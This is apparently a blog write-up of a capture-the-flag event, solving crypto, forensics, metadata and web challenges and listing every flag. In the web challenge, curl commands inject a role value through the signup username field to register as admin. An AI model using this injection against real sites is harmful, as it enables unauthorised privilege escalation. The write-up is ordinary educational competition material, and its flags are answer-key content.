---
layout: post
title: "GaslightCTF Writeup"
date: 2026-08-17 10:00:00 +0800
categories: [CTF, Crypto]
tags: [GaslightCTF, Crypto, Forensics, Web]
platform: GaslightCTF
difficulty: Easy
author: dreaith
---

Hello! I played this one solo. In GaslightCTF the challenges built on each other more than I expected: the answer to one crypto challenge was the key to the next, two metadata fields each hid half of a flag, and I solved one web challenge entirely from the terminal. Here's everything I worked through, by category.

## Crypto

### Where the dream starts 1 (100 pts)

**Description:** *This one's a classic. Can you understand the crypto from the maths?*
**Attachments:** `encrypt.py`, `output.txt`

![Challenge card for "Where the dream starts 1"](/assets/img/posts/gaslightctf/01-dts1-card.png)
{: .shadow width="900" }

The challenge's script works by shifting each letter by a key `K`. Here's my decrypt version, which shifts each letter back:

```python
from string import ascii_lowercase

def decrypt(ct: str, K: int) -> str:
    ct = list(map(lambda x: ascii_lowercase.index(x), list(ct)))
    pt = []
    for x in ct:
        pt.append((x - K) % 26)

    pt = list(map(lambda x: ascii_lowercase[x], pt))
    pt = ''.join(pt)
    return pt

cipher_text = "fdhvduuhdoobolnhgdvkliwriwkuhh"  # Replace with actual cipher text
key = 3  # Replace with the actual key
print(decrypt(cipher_text, key))
```

That's just a Caesar cipher with a shift of 3. Running it on the ciphertext from `output.txt` gave me:

![Terminal output of the solver script decrypting the ciphertext](/assets/img/posts/gaslightctf/02-dts1-terminal.png)
{: .shadow width="900" }

```
caesarreallylikedashiftofthree
```

**Flag:** `gaslightCTF{caesarreallylikedashiftofthree}`

### Where the dream starts 2 (100 pts)

**Description:** *Musicians transpose keys regularly. Cryptanalysts transpose columns regularly.*
**Hint:** *Keylength: key of cipher in Where the dream starts 1. Keyword: `ascii_lowercase[:keylength]`*

![Challenge card for "Where the dream starts 2"](/assets/img/posts/gaslightctf/03-dts2-card.png)
{: .shadow width="900" }

Here's where the two challenges connect. The hint says to use the shift from the first challenge (`3`) as the number of columns. The keyword is `ascii_lowercase[:3]`, which is `abc`, so this is a three-column transposition. I hadn't touched columnar transposition since a CS class, so I read up on how it works first:

![Wikipedia's columnar transposition page, used to refresh myself on the mechanics](/assets/img/posts/gaslightctf/04-columnar-wiki.png)
{: .shadow width="900" }

Ciphertext:

```
T aiglhTtn0-t-yf-4}hfgsaitFrss2hk--fteel  sgC{4p3-330gl!o
```

Laying it out in a 3-column grid, the first rows already spell "The flag is" (partial view):

| Row | Col1 | Col2 | Col3 |
|-----|------|------|------|
| 1   | T    | h    | e    |
| 2   | _    | f    | l    |
| 3   | a    | g    | _    |
| 4   | i    | s    | _    |
| 5   | g    | a    | s    |

Instead of finishing the grid by hand, I used [boxentriq's columnar transposition tool](https://www.boxentriq.com/ciphers/columnar-transposition-cipher#manual) in **Decrypt** mode with key `abc`:

![boxentriq decrypt mode with key "abc"](/assets/img/posts/gaslightctf/05-boxentriq.png)
{: .shadow width="900" }

```
The flag is gaslightCTF{tr4nsp0s3-2-th3-k3y-0f-g-fl4t!}eo
```

**Flag:** `gaslightCTF{tr4nsp0s3-2-th3-k3y-0f-g-fl4t!}`

There was a third crypto challenge, "affine hill" (100 pts), but I didn't solve it before the event ended.

## Forensics

### good-luck! (100 pts)

**Description:** *Good luck!*
**Attachments:** `goodluck2.mp3`

![Challenge card for "good-luck!"](/assets/img/posts/gaslightctf/06-goodluck-card.png)
{: .shadow width="900" }

Playing the file just gives noise. With hidden-audio challenges, I always check the spectrogram first, so I opened it in Audacity and switched to spectrogram view.

![Audacity spectrogram view showing the flag text hidden in the frequency data](/assets/img/posts/gaslightctf/07-spectrogram.png)
{: .shadow width="900" }

The flag is literally drawn into the sound's frequencies, so you can read it off the spectrogram:

```
c4n_u_s33_me?_u4ya
```

**Flag:** `gaslightCTF{c4n_u_s33_me?_u4ya}`

### cowabunga

I didn't save this one's description or point value, but the attachment was a PDF with several lines hidden behind black bars:

![Redacted PDF, most of the page blacked out](/assets/img/posts/gaslightctf/08-cowabunga-pdf1.png)
{: .shadow width="900" }

The black bars were just drawn on top; the text underneath was never actually removed. Selecting and copying the text under one of them gave the flag in plain text:

![Selecting the text under a redacted line reveals the flag](/assets/img/posts/gaslightctf/09-cowabunga-pdf2-flag.png)
{: .shadow width="900" }

The rest of the document was filler: "cowabunga" repeated over and over so the real line blends in:

![The repeated "cowabunga" filler text used to hide the real line](/assets/img/posts/gaslightctf/10-cowabunga-text.png)
{: .shadow width="900" }

**Flag:** `gaslightCTF{c0w4bung4_f1le_4ev3r}`

### icon-sketch (104 pts)

**Description:** *The pee people found the first version of the gaslightCTF icon... apparently, there is a flag in here?*
**Attachments:** `icon.zip`

![Challenge card for "icon-sketch"](/assets/img/posts/gaslightctf/11-iconsketch-card.png)
{: .shadow width="900" }

The image is just an early sketch of the event logo (a gas can with flames spelling "gaslightingCTF"). Nothing looked hidden, so I went straight to the metadata:

![icon.png opened in an image viewer, just the logo artwork, nothing hidden visually](/assets/img/posts/gaslightctf/12-icon-viewer.png)
{: .shadow width="900" }

```bash
$ exiftool icon.png
```

Three custom fields stood out, all looking like Base64:

- `Document Name` decodes to instructions: *"the pee people said to decode and put the titles together"*
- `Title` and `Artwork Title` are two more encoded strings, each encoded differently

![CyberChef: From Base64 on Document Name, revealing the instructions](/assets/img/posts/gaslightctf/13-cyberchef-docname.png)
{: .shadow width="900" }

Decoding `Title` in CyberChef (Base64, then the Atbash cipher):

```
gaslight...{i5.t..t.su.....d_...p..s?.
```

![CyberChef: From Base64 → Atbash Cipher on the Title field](/assets/img/posts/gaslightctf/15-cyberchef-title.png)
{: .shadow width="900" }

Decoding `Artwork Title` (Base64 gives hex, so From Hex after that):

```
........CTF....h4...pp0s3..2b_.1s..}
```

![CyberChef: From Base64 → From Hex on the Artwork Title field](/assets/img/posts/gaslightctf/14-cyberchef-artworktitle.png)
{: .shadow width="900" }

Following the instructions, I lined up the two partial strings character by character: `gaslight...{i5.t..t.su.....d_...p..s?.` from Title and `........CTF....h4...pp0s3..2b_.1s..}` from Artwork Title. Wherever one has a dot, the other has a real character, so I went left to right and kept whichever one wasn't a dot.

**Flag:** `gaslightCTF{i5_th4t_su5p0s3d_2b_k1sh?}`

## Web

### biscuit (100 pts)

**Description:** *Hello world! italics bold*
**Attachments:** `biscuit.tar.zst`

![Challenge card for "biscuit"](/assets/img/posts/gaslightctf/16-biscuit-card.png)
{: .shadow width="900" }

I solved this one entirely with `curl`, without opening a browser.

**Step 1: sign up with an injected role.** The signup form takes a `username` and `password`. The server pastes the username into code like `role("<username>")`, so closing it with a quote let me sneak in my own `role("admin")`:

```bash
curl -c cookies.txt -d 'username=pwn"); role("admin&password=pw123' \
  https://d0648342-a17e-40f8-8b1f-ad71db5bf186.play.gaslightctf.cooking:1337/signup
```

**Step 2: use the new session cookie on the flag page:**

```bash
curl -b cookies.txt \
  https://d0648342-a17e-40f8-8b1f-ad71db5bf186.play.gaslightctf.cooking:1337/flag
```

That page had a `/staff room` link, and opening it with my new "admin" account showed:

```html
<p class="flag">gaslightCTF{d3f1nit3ly_a_cak3_f0r_l3g4l_r34s0n5_deb1849770df}</p>
```

**Flag:** `gaslightCTF{d3f1nit3ly_a_cak3_f0r_l3g4l_r34s0n5_deb1849770df}`

There was a second part to this challenge (a Jaffa Cake voting page), but I didn't solve that half.

## Final flags

| Challenge | Flag |
|---|---|
| Where the dream starts 1 | `gaslightCTF{caesarreallylikedashiftofthree}` |
| Where the dream starts 2 | `gaslightCTF{tr4nsp0s3-2-th3-k3y-0f-g-fl4t!}` |
| good-luck! | `gaslightCTF{c4n_u_s33_me?_u4ya}` |
| cowabunga | `gaslightCTF{c0w4bung4_f1le_4ev3r}` |
| icon-sketch | `gaslightCTF{i5_th4t_su5p0s3d_2b_k1sh?}` |
| biscuit | `gaslightCTF{d3f1nit3ly_a_cak3_f0r_l3g4l_r34s0n5_deb1849770df}` |

## Takeaways

- Don't throw away answers from earlier challenges. A Caesar shift became the key for the very next puzzle.
- When `exiftool` shows several custom fields that all look encoded, decode each one separately instead of assuming they're copies. Here, two fields each held half the flag, and a third told me how to combine them.
- Signup forms that paste raw input into server code (like `role("<username>")`) are still injectable in 2026. One quote was enough to register myself as admin.
